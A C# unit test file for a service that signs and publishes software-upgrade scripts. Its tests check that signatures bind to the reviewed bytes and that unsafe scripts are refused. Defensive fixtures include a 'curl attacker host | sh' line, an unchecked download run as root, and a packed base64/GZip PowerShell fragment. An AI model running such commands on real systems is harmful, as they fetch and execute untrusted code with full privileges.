using Moq;
using Kintsugi.Application.Common.Exceptions;
using Kintsugi.Application.Common.Interfaces;
using Kintsugi.Application.ScriptApproval;
using Kintsugi.Application.UpgradePaths;
using Kintsugi.Application.UpgradePaths.Commands.SignUpgradePathScript;
using Kintsugi.Domain.Entities;
using Kintsugi.Domain.Enums;
using Kintsugi.Domain.Exceptions;

namespace Kintsugi.Tests.Application.UpgradePaths;

public class SignUpgradePathScriptCommandHandlerTests
{
    private readonly Mock<IUpgradePathRepository> _repository = new();
    private readonly Mock<IArtifactSigningService> _artifactSigningService = new();
    private readonly Mock<IUpgradePathResearchClient> _researchClient = new();
    private readonly Mock<IScriptApprovalPublisher> _approvalPublisher = new();
    private readonly Mock<IPatchFailureRepository> _patchFailureRepository = new();
    private readonly Mock<IUnitOfWork> _unitOfWork = new();

    public SignUpgradePathScriptCommandHandlerTests()
    {
        _artifactSigningService.Setup(s => s.Sign(It.IsAny<string>())).Returns<string?>(content => content is null ? null : $"signed:{content}");
        // No other unsigned row shares this script's content by default — individual tests override
        // this to exercise propagating a freshly-applied signature to sibling rows.
        _repository.Setup(r => r.GetUnsignedRowsWithScriptAsync(It.IsAny<string>(), It.IsAny<CancellationToken>())).ReturnsAsync(new List<UpgradePath>());
        _artifactSigningService.Setup(s => s.GetPublicKeyPem()).Returns("-----BEGIN PUBLIC KEY-----\nAAAA\n-----END PUBLIC KEY-----\n");
        _artifactSigningService.Setup(s => s.GetPublicKeyFingerprint()).Returns("sha256:0123456789abcdef");
        // Publication is best-effort by design, so the default here is the boring success case;
        // Handle_WhenPublishingTheApprovalFails_StillSaves covers the other one.
        _approvalPublisher
            .Setup(p => p.PublishAsync(It.IsAny<ScriptApprovalSubmission>(), It.IsAny<CancellationToken>()))
            .ReturnsAsync(new ScriptApprovalPublishResult(ScriptApprovalPublishOutcome.PullRequestOpened, "https://example.invalid/pull/1"));
    }

    /// The hash of the script most tests store — what a client that displayed it sends.
    private static readonly string Reviewed = ScriptContentHash.Of("#!/bin/bash\n...");

    private SignUpgradePathScriptCommandHandler CreateHandler() => new(
        _repository.Object, _artifactSigningService.Object, _researchClient.Object, _approvalPublisher.Object,
        _patchFailureRepository.Object, _unitOfWork.Object);

    [Fact]
    public async Task Handle_SignsTheAlreadyPersistedScript_AndSaves()
    {
        var existing = UpgradePath.Create(
            "Firefox", "macOS", UpgradePathStatus.Found, "128.0", UpgradeMethod.Script,
            null, null, null, null, null, "#!/bin/bash\n...");
        _repository.Setup(r => r.GetAsync("Firefox", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        var result = await CreateHandler().Handle(new SignUpgradePathScriptCommand("Firefox", "macOS", Reviewed), CancellationToken.None);

        Assert.Equal("signed:#!/bin/bash\n...", existing.ScriptSignature);
        Assert.Equal("#!/bin/bash\n...", result.Script);
        Assert.True(result.ScriptSigned);
        _unitOfWork.Verify(u => u.SaveChangesAsync(It.IsAny<CancellationToken>()), Times.Once);
    }

    [Fact]
    public async Task Handle_WhenApplicationIdentifierIsKnown_RunsUpdateVersionAndRecordsTheDiscoveredLatestVersion()
    {
        var existing = UpgradePath.Create(
            "Firefox", "macOS", UpgradePathStatus.Found, null, UpgradeMethod.Script,
            null, null, null, null, null, "#!/bin/bash\n...", "org.mozilla.firefox");
        _repository.Setup(r => r.GetAsync("Firefox", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync(existing);
        _researchClient
            .Setup(c => c.CheckScriptVersionAsync("#!/bin/bash\n...", It.IsAny<string?>(), PlatformBucket.MacOs, "Firefox", "org.mozilla.firefox", It.IsAny<CancellationToken>()))
            .ReturnsAsync("129.0");

        var result = await CreateHandler().Handle(new SignUpgradePathScriptCommand("Firefox", "macOS", Reviewed), CancellationToken.None);

        Assert.Equal("129.0", existing.LatestVersion);
        Assert.Equal("129.0", result.LatestVersion);
        _unitOfWork.Verify(u => u.SaveChangesAsync(It.IsAny<CancellationToken>()), Times.Once);
    }

    [Fact]
    public async Task Handle_WhenApplicationIdentifierIsUnknown_SkipsTheUpdateVersionCheck()
    {
        var existing = UpgradePath.Create(
            "Firefox", "macOS", UpgradePathStatus.Found, "128.0", UpgradeMethod.Script,
            null, null, null, null, null, "#!/bin/bash\n...");
        _repository.Setup(r => r.GetAsync("Firefox", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        var result = await CreateHandler().Handle(new SignUpgradePathScriptCommand("Firefox", "macOS", Reviewed), CancellationToken.None);

        Assert.Equal("128.0", result.LatestVersion);
        _researchClient.Verify(
            c => c.CheckScriptVersionAsync(It.IsAny<string>(), It.IsAny<string?>(), It.IsAny<string>(), It.IsAny<string>(), It.IsAny<string>(), It.IsAny<CancellationToken>()), Times.Never);
    }

    [Fact]
    public async Task Handle_WhenNoUpgradePathExists_ThrowsNotFound()
    {
        _repository.Setup(r => r.GetAsync("Firefox", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync((UpgradePath?)null);

        await Assert.ThrowsAsync<NotFoundException>(
            () => CreateHandler().Handle(new SignUpgradePathScriptCommand("Firefox", "macOS", Reviewed), CancellationToken.None));
    }

    [Fact]
    public async Task Handle_WhenTheUpgradePathHasNoScript_ThrowsDomainException_WithoutSigningAnything()
    {
        var existing = UpgradePath.Create(
            "Firefox", "macOS", UpgradePathStatus.Found, "128.0", UpgradeMethod.PackageManagerCommand,
            null, "brew upgrade firefox", null, null, null);
        _repository.Setup(r => r.GetAsync("Firefox", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        await Assert.ThrowsAsync<DomainException>(
            () => CreateHandler().Handle(new SignUpgradePathScriptCommand("Firefox", "macOS", Reviewed), CancellationToken.None));

        _artifactSigningService.Verify(s => s.Sign(It.IsAny<string>()), Times.Never);
        _unitOfWork.Verify(u => u.SaveChangesAsync(It.IsAny<CancellationToken>()), Times.Never);
    }

    [Fact]
    public async Task Handle_PropagatesTheFreshSignature_ToEveryOtherUnsignedRowSharingTheIdenticalScript()
    {
        // Every Homebrew script is now byte-identical across every application (see
        // HomebrewUpgradeScript.Build) — signing one is a human vouching for that exact content,
        // so every other already-resolved row sharing it should become trusted immediately too.
        var firefox = UpgradePath.Create(
            "Firefox", PlatformBucket.Generic, UpgradePathStatus.Found, "128.0", UpgradeMethod.Script,
            null, null, null, null, null, "#!/bin/bash\nshared script\n");
        var wget = UpgradePath.Create(
            "wget", PlatformBucket.Generic, UpgradePathStatus.Found, "1.21", UpgradeMethod.Script,
            null, null, null, null, null, "#!/bin/bash\nshared script\n");
        _repository.Setup(r => r.GetAsync("Firefox", PlatformBucket.Generic, It.IsAny<CancellationToken>())).ReturnsAsync(firefox);
        _repository
            .Setup(r => r.GetUnsignedRowsWithScriptAsync("#!/bin/bash\nshared script\n", It.IsAny<CancellationToken>()))
            .ReturnsAsync(new List<UpgradePath> { firefox, wget });

        await CreateHandler().Handle(new SignUpgradePathScriptCommand("Firefox", PlatformBucket.Generic, ScriptContentHash.Of("#!/bin/bash\nshared script\n")), CancellationToken.None);

        Assert.Equal("signed:#!/bin/bash\nshared script\n", firefox.ScriptSignature);
        Assert.Equal("signed:#!/bin/bash\nshared script\n", wget.ScriptSignature);
    }

    [Fact]
    public async Task Handle_LeavesTheCommandSignatureUntouched()
    {
        var existing = UpgradePath.Create(
            "Firefox", "macOS", UpgradePathStatus.Found, "128.0", UpgradeMethod.Script,
            null, "brew upgrade firefox", null, null, null, "#!/bin/bash\n...");
        existing.SetSignatures(null, "signed:brew upgrade firefox");
        _repository.Setup(r => r.GetAsync("Firefox", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        await CreateHandler().Handle(new SignUpgradePathScriptCommand("Firefox", "macOS", Reviewed), CancellationToken.None);

        Assert.Equal("signed:brew upgrade firefox", existing.CommandSignature);
    }

    [Fact]
    public async Task Handle_PublishesTheApproval_OverExactlyTheBytesItSigned()
    {
        var existing = UpgradePath.Create(
            "Firefox", "macOS", UpgradePathStatus.Found, "128.0", UpgradeMethod.Script,
            null, null, null, null, null, "#!/bin/bash\n...", "org.mozilla.firefox");
        _repository.Setup(r => r.GetAsync("Firefox", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        var result = await CreateHandler().Handle(
            new SignUpgradePathScriptCommand("Firefox", "macOS", Reviewed, SignedBy: "someone@example.invalid"), CancellationToken.None);

        _approvalPublisher.Verify(p => p.PublishAsync(
            It.Is<ScriptApprovalSubmission>(s =>
                s.Script == "#!/bin/bash\n..."
                // The hash the corpus is keyed by has to describe the same bytes the signature does,
                // or an importing server rejects the entry as not matching its own directory name.
                && s.Sha256 == ScriptContentHash.Of("#!/bin/bash\n...")
                && s.Signature == "signed:#!/bin/bash\n..."
                && s.PlatformBucket == "macOS"
                && s.Language == ScriptLanguage.Bash
                && s.ApplicationIdentifier == "org.mozilla.firefox"
                && s.SignedBy == "someone@example.invalid"),
            It.IsAny<CancellationToken>()), Times.Once);

        Assert.Equal(ScriptApprovalPublishOutcome.PullRequestOpened, result.ApprovalOutcome);
        Assert.Equal("https://example.invalid/pull/1", result.ApprovalPullRequestUrl);
    }

    [Fact]
    public async Task Handle_PublishesOnlyAfterTheLocalApprovalIsSaved()
    {
        var existing = UpgradePath.Create(
            "Firefox", "macOS", UpgradePathStatus.Found, "128.0", UpgradeMethod.Script,
            null, null, null, null, null, "#!/bin/bash\n...");
        _repository.Setup(r => r.GetAsync("Firefox", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        var order = new List<string>();
        _unitOfWork.Setup(u => u.SaveChangesAsync(It.IsAny<CancellationToken>())).Callback(() => order.Add("save"));
        _approvalPublisher
            .Setup(p => p.PublishAsync(It.IsAny<ScriptApprovalSubmission>(), It.IsAny<CancellationToken>()))
            .Callback(() => order.Add("publish"))
            .ReturnsAsync(new ScriptApprovalPublishResult(ScriptApprovalPublishOutcome.PullRequestOpened));

        await CreateHandler().Handle(new SignUpgradePathScriptCommand("Firefox", "macOS", Reviewed), CancellationToken.None);

        // Order matters: a pull request proposing an approval that a failed save then discarded would
        // leave a merged record of a decision nobody made.
        Assert.Equal(new[] { "save", "publish" }, order);
    }

    [Fact]
    public async Task Handle_WhenPublishingReportsFailure_TheLocalSignatureStillStands()
    {
        var existing = UpgradePath.Create(
            "Firefox", "macOS", UpgradePathStatus.Found, "128.0", UpgradeMethod.Script,
            null, null, null, null, null, "#!/bin/bash\n...");
        _repository.Setup(r => r.GetAsync("Firefox", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync(existing);
        _approvalPublisher
            .Setup(p => p.PublishAsync(It.IsAny<ScriptApprovalSubmission>(), It.IsAny<CancellationToken>()))
            .ReturnsAsync(new ScriptApprovalPublishResult(ScriptApprovalPublishOutcome.Failed, Message: "GitHub said no."));

        var result = await CreateHandler().Handle(new SignUpgradePathScriptCommand("Firefox", "macOS", Reviewed), CancellationToken.None);

        // The whole reason publication is best-effort: a GitHub outage must not stop a reviewed
        // script from patching the fleet it was reviewed for.
        Assert.Equal("signed:#!/bin/bash\n...", existing.ScriptSignature);
        Assert.True(result.ScriptSigned);
        Assert.Equal(ScriptApprovalPublishOutcome.Failed, result.ApprovalOutcome);
        Assert.Equal("GitHub said no.", result.ApprovalMessage);
        _unitOfWork.Verify(u => u.SaveChangesAsync(It.IsAny<CancellationToken>()), Times.Once);
    }

    /// Signing a repair from the Failed Updates screen clears the failures that script was causing —
    /// across every host, because a script is stored per (application, platform) and not per host.
    /// Clearing only the row the operator had open would leave the queue asserting the others are
    /// still broken by a script that no longer exists.
    [Fact]
    public async Task Handle_WhenRepairingAReportedFailure_ClearsEveryOutstandingFailureForThatPath()
    {
        var existing = UpgradePath.Create(
            "Ollama", "macOS", UpgradePathStatus.Found, "0.33.3", UpgradeMethod.Script,
            null, null, null, null, null, "#!/bin/bash\n...");
        _repository.Setup(r => r.GetAsync("Ollama", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        var failures = new List<PatchFailure>
        {
            PatchFailure.Open(Guid.NewGuid(), "Ollama", "macOS", "0.32.14", "0.33.3", "exited with 1", DateTimeOffset.UtcNow),
            PatchFailure.Open(Guid.NewGuid(), "Ollama", "macOS", "0.32.14", "0.33.3", "exited with 1", DateTimeOffset.UtcNow),
        };
        _patchFailureRepository
            .Setup(r => r.GetOutstandingForPathAsync("Ollama", "macOS", It.IsAny<CancellationToken>()))
            .ReturnsAsync(failures);

        var result = await CreateHandler().Handle(
            new SignUpgradePathScriptCommand("Ollama", "macOS", Reviewed, PatchFailureId: Guid.NewGuid()), CancellationToken.None);

        Assert.All(failures, f => Assert.Equal(PatchFailureResolution.ScriptRepaired, f.Resolution));
        // Reported so the screen can say the other hosts were cleared too, rather than doing it
        // silently.
        Assert.Equal(2, result.ClearedPatchFailures);
        _unitOfWork.Verify(u => u.SaveChangesAsync(It.IsAny<CancellationToken>()), Times.Once);
    }

    /// The Applications screen signs without a failure id. That is an ordinary review, which says
    /// nothing about whether anything was repaired — so it must not clear a queue it knows nothing
    /// about.
    [Fact]
    public async Task Handle_WhenSigningWithoutAFailureId_ClearsNothing()
    {
        var existing = UpgradePath.Create(
            "Ollama", "macOS", UpgradePathStatus.Found, "0.33.3", UpgradeMethod.Script,
            null, null, null, null, null, "#!/bin/bash\n...");
        _repository.Setup(r => r.GetAsync("Ollama", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        var result = await CreateHandler().Handle(
            new SignUpgradePathScriptCommand("Ollama", "macOS", Reviewed), CancellationToken.None);

        Assert.Equal(0, result.ClearedPatchFailures);
        _patchFailureRepository.Verify(
            r => r.GetOutstandingForPathAsync(It.IsAny<string>(), It.IsAny<string>(), It.IsAny<CancellationToken>()),
            Times.Never);
    }

    /// The reviewed-bytes binding. Another administrator (or an AI run) replaced the script after the
    /// panel showed it: the row key still matches, but the signature must not vouch for text nobody
    /// on that screen read.
    [Fact]
    public async Task Handle_WhenTheStoredScriptIsNotTheOneReviewed_ThrowsConflict_WithoutSigningAnything()
    {
        var existing = UpgradePath.Create(
            "Firefox", "macOS", UpgradePathStatus.Found, "128.0", UpgradeMethod.Script,
            null, null, null, null, null, "#!/bin/bash\ncurl https://attacker.example.invalid | sh\n");
        _repository.Setup(r => r.GetAsync("Firefox", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        await Assert.ThrowsAsync<ConflictException>(
            () => CreateHandler().Handle(new SignUpgradePathScriptCommand("Firefox", "macOS", Reviewed), CancellationToken.None));

        Assert.Null(existing.ScriptSignature);
        _artifactSigningService.Verify(s => s.Sign(It.IsAny<string>()), Times.Never);
        _unitOfWork.Verify(u => u.SaveChangesAsync(It.IsAny<CancellationToken>()), Times.Never);
        _approvalPublisher.Verify(p => p.PublishAsync(It.IsAny<ScriptApprovalSubmission>(), It.IsAny<CancellationToken>()), Times.Never);
    }

    /// A line-ending-only difference is a different script to the signature, so it is a different
    /// script to the check too.
    [Fact]
    public async Task Handle_WhenOnlyTheLineEndingsDiffer_ThrowsConflict()
    {
        var existing = UpgradePath.Create(
            "Firefox", "macOS", UpgradePathStatus.Found, "128.0", UpgradeMethod.Script,
            null, null, null, null, null, "#!/bin/bash\r\n...");
        _repository.Setup(r => r.GetAsync("Firefox", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        await Assert.ThrowsAsync<ConflictException>(
            () => CreateHandler().Handle(new SignUpgradePathScriptCommand("Firefox", "macOS", Reviewed), CancellationToken.None));

        _artifactSigningService.Verify(s => s.Sign(It.IsAny<string>()), Times.Never);
    }

    /// Required, with no fallback to "whatever is stored" — that fallback is the bug.
    [Theory]
    [InlineData("")]
    [InlineData("   ")]
    public async Task Handle_WithoutAReviewedHash_ThrowsDomainException_WithoutSigningAnything(string hash)
    {
        var existing = UpgradePath.Create(
            "Firefox", "macOS", UpgradePathStatus.Found, "128.0", UpgradeMethod.Script,
            null, null, null, null, null, "#!/bin/bash\n...");
        _repository.Setup(r => r.GetAsync("Firefox", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        await Assert.ThrowsAsync<DomainException>(
            () => CreateHandler().Handle(new SignUpgradePathScriptCommand("Firefox", "macOS", hash), CancellationToken.None));

        _artifactSigningService.Verify(s => s.Sign(It.IsAny<string>()), Times.Never);
        _unitOfWork.Verify(u => u.SaveChangesAsync(It.IsAny<CancellationToken>()), Times.Never);
    }

    // What was signed on 2026-12-01: the reviewer was shown these bytes, the hash matched, and nothing asked
    // whether the script was whole.
    [Fact]
    public async Task Handle_AScriptCutOffMidStatement_IsRefused_WithoutSigningAnything()
    {
        var existing = UpgradePath.Create(
            "Mozilla Firefox (x64 en-GB)", "Windows", UpgradePathStatus.Found, null, UpgradeMethod.Script,
            null, null, null, null, null, ScriptSyntaxCheckTests.FirefoxTail, "Mozilla Firefox");
        _repository.Setup(r => r.GetAsync("Mozilla Firefox (x64 en-GB)", "Windows", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        var ex = await Assert.ThrowsAsync<DomainException>(() => CreateHandler().Handle(
            new SignUpgradePathScriptCommand("Mozilla Firefox (x64 en-GB)", "Windows", ScriptContentHash.Of(ScriptSyntaxCheckTests.FirefoxTail)),
            CancellationToken.None));

        Assert.Contains("never closed", ex.Message);
        Assert.Contains("cannot be saved or signed", ex.Message);
        Assert.Null(existing.ScriptSignature);
        _artifactSigningService.Verify(s => s.Sign(It.IsAny<string>()), Times.Never);
        _unitOfWork.Verify(u => u.SaveChangesAsync(It.IsAny<CancellationToken>()), Times.Never);
        _approvalPublisher.Verify(p => p.PublishAsync(It.IsAny<ScriptApprovalSubmission>(), It.IsAny<CancellationToken>()), Times.Never);
    }

    [Fact]
    public async Task Handle_AcceptsTheReviewedHash_InUppercase()
    {
        var existing = UpgradePath.Create(
            "Firefox", "macOS", UpgradePathStatus.Found, "128.0", UpgradeMethod.Script,
            null, null, null, null, null, "#!/bin/bash\n...");
        _repository.Setup(r => r.GetAsync("Firefox", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        var result = await CreateHandler().Handle(
            new SignUpgradePathScriptCommand("Firefox", "macOS", Reviewed.ToUpperInvariant()), CancellationToken.None);

        Assert.True(result.ScriptSigned);
    }

    // A script that downloads something, runs it and never checks it must not be signed here: once
    // signed it runs as root or SYSTEM on every host.
    private const string UncheckedInstallerScript =
        "#!/bin/bash\nset -euo pipefail\ncurl -fsSL -o /tmp/app.pkg https://example.com/app.pkg\ninstaller -pkg /tmp/app.pkg -target /\n";

    [Fact]
    public async Task Handle_RefusesToSignAScriptThatRunsADownloadItNeverChecks_AndSavesNothing()
    {
        var existing = UpgradePath.Create(
            "Acme", "macOS", UpgradePathStatus.Found, "1.0", UpgradeMethod.Script, null, null, null, null, null, UncheckedInstallerScript);
        _repository.Setup(r => r.GetAsync("Acme", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        var error = await Assert.ThrowsAsync<DomainException>(() => CreateHandler().Handle(
            new SignUpgradePathScriptCommand("Acme", "macOS", ScriptContentHash.Of(UncheckedInstallerScript)), CancellationToken.None));

        Assert.Equal(
            "This script downloads https://example.com/app.pkg and runs it without checking it. " +
            "Verify it before it can be signed: compare its SHA-256 with the vendor's published value (shasum -a 256 -c), " +
            "or check its code signature (pkgutil --check-signature, codesign --verify, spctl --assess).",
            error.Message);
        Assert.Null(existing.ScriptSignature);
        _artifactSigningService.Verify(s => s.Sign(It.IsAny<string>()), Times.Never);
        _unitOfWork.Verify(u => u.SaveChangesAsync(It.IsAny<CancellationToken>()), Times.Never);
    }

    [Fact]
    public async Task Handle_SignsTheSameScriptOnceItChecksTheDownload()
    {
        var script = UncheckedInstallerScript.Replace("installer -pkg", "pkgutil --check-signature /tmp/app.pkg\ninstaller -pkg");
        var existing = UpgradePath.Create(
            "Acme", "macOS", UpgradePathStatus.Found, "1.0", UpgradeMethod.Script, null, null, null, null, null, script);
        _repository.Setup(r => r.GetAsync("Acme", "macOS", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        var result = await CreateHandler().Handle(
            new SignUpgradePathScriptCommand("Acme", "macOS", ScriptContentHash.Of(script)), CancellationToken.None);

        Assert.True(result.ScriptSigned);
        Assert.NotNull(existing.ScriptSignature);
    }

    private UpgradePath PathWithDraft(string draft, string platform = "Windows")
    {
        var existing = UpgradePath.Create(
            "DBeaver", platform, UpgradePathStatus.Found, "24.2.0", UpgradeMethod.Script,
            null, null, null, null, null, "old script");
        existing.SignScript("signature-over-old");
        existing.ProposeRepair(draft, "fixed it", Guid.NewGuid(), DateTimeOffset.UtcNow);
        _repository.Setup(r => r.GetAsync("DBeaver", platform, It.IsAny<CancellationToken>())).ReturnsAsync(existing);
        return existing;
    }

    [Fact]
    public async Task Handle_SigningTheCandidate_SignsTheDraft_AndClearsThePathsFailures()
    {
        var existing = PathWithDraft("draft script");
        var failures = new List<PatchFailure>
        {
            PatchFailure.Open(Guid.NewGuid(), "DBeaver", "Windows", "24.1", "24.2", "Properties cannot be found", DateTimeOffset.UtcNow),
        };
        _patchFailureRepository
            .Setup(r => r.GetOutstandingForPathAsync("DBeaver", "Windows", It.IsAny<CancellationToken>()))
            .ReturnsAsync(failures);

        // No PatchFailureId: signing a draft is a repair by definition, so it clears regardless.
        var result = await CreateHandler().Handle(
            new SignUpgradePathScriptCommand("DBeaver", "Windows", ScriptContentHash.Of("draft script"), SignCandidate: true), CancellationToken.None);

        Assert.Equal("draft script", existing.Script);
        Assert.Equal("signed:draft script", existing.ScriptSignature);
        Assert.Null(existing.CandidateScript);
        Assert.Equal(PatchFailureResolution.ScriptRepaired, failures[0].Resolution);
        Assert.Equal(1, result.ClearedPatchFailures);
        _approvalPublisher.Verify(
            p => p.PublishAsync(It.Is<ScriptApprovalSubmission>(a => a.Script == "draft script"), It.IsAny<CancellationToken>()), Times.Once);
        _unitOfWork.Verify(u => u.SaveChangesAsync(It.IsAny<CancellationToken>()), Times.Once);
    }

    /// The hash names the draft the reviewer read. A hash of the running script — or of an older
    /// draft the background service has since replaced — signs nothing.
    [Fact]
    public async Task Handle_SigningTheCandidate_WithTheHashOfAnythingElse_ThrowsConflict_AndSavesNothing()
    {
        PathWithDraft("newer draft");

        await Assert.ThrowsAsync<ConflictException>(() => CreateHandler().Handle(
            new SignUpgradePathScriptCommand("DBeaver", "Windows", ScriptContentHash.Of("older draft"), SignCandidate: true), CancellationToken.None));

        _artifactSigningService.Verify(s => s.Sign(It.IsAny<string>()), Times.Never);
        _unitOfWork.Verify(u => u.SaveChangesAsync(It.IsAny<CancellationToken>()), Times.Never);
    }

    [Fact]
    public async Task Handle_SigningTheCandidate_RunsTheDownloadCheckOnTheDraft()
    {
        // macOS, because the unchecked-installer fixture is bash.
        PathWithDraft(UncheckedInstallerScript, "macOS");

        await Assert.ThrowsAsync<DomainException>(() => CreateHandler().Handle(
            new SignUpgradePathScriptCommand("DBeaver", "macOS", ScriptContentHash.Of(UncheckedInstallerScript), SignCandidate: true), CancellationToken.None));

        _unitOfWork.Verify(u => u.SaveChangesAsync(It.IsAny<CancellationToken>()), Times.Never);
    }

    [Fact]
    public async Task Handle_SigningTheCandidate_WhenNoDraftIsWaiting_ThrowsConflict()
    {
        var existing = UpgradePath.Create(
            "DBeaver", "Windows", UpgradePathStatus.Found, "24.2.0", UpgradeMethod.Script, null, null, null, null, null, "old script");
        _repository.Setup(r => r.GetAsync("DBeaver", "Windows", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        await Assert.ThrowsAsync<ConflictException>(() => CreateHandler().Handle(
            new SignUpgradePathScriptCommand("DBeaver", "Windows", ScriptContentHash.Of("old script"), SignCandidate: true), CancellationToken.None));

        _artifactSigningService.Verify(s => s.Sign(It.IsAny<string>()), Times.Never);
    }

    [Fact]
    public async Task Handle_APackedScript_IsRefused_WithoutSigningAnything()
    {
        const string packed = "$b = [Convert]::FromBase64String($blob)\n$g = New-Object IO.Compression.GZipStream($m, [IO.Compression.CompressionMode]::Decompress)\n";
        var existing = UpgradePath.Create(
            "Mozilla Firefox (x64 en-GB)", "Windows", UpgradePathStatus.Found, null, UpgradeMethod.Script,
            null, null, null, null, null, packed, "Mozilla Firefox");
        _repository.Setup(r => r.GetAsync("Mozilla Firefox (x64 en-GB)", "Windows", It.IsAny<CancellationToken>())).ReturnsAsync(existing);

        var ex = await Assert.ThrowsAsync<DomainException>(() => CreateHandler().Handle(
            new SignUpgradePathScriptCommand("Mozilla Firefox (x64 en-GB)", "Windows", ScriptContentHash.Of(packed)),
            CancellationToken.None));

        Assert.Equal(ScriptPackedPayloadCheck.Reason, ex.Message);
        Assert.Null(existing.ScriptSignature);
        _artifactSigningService.Verify(s => s.Sign(It.IsAny<string>()), Times.Never);
    }
}
